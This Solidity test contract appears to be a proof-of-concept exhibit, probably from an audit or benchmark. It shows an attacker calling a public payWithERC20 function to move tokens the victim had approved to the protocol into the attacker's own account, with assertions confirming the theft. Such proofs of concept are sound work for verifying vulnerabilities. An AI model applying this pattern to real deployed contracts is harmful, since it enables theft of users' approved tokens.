// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // admin setup: enable token as payment address and set cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim holds tokens and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker calls public payWithERC20 to pull victim's tokens
        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal tokens");
        assertLt(mockToken.balanceOf(victim), beforeBal, "victim balance unchanged");
    }
}
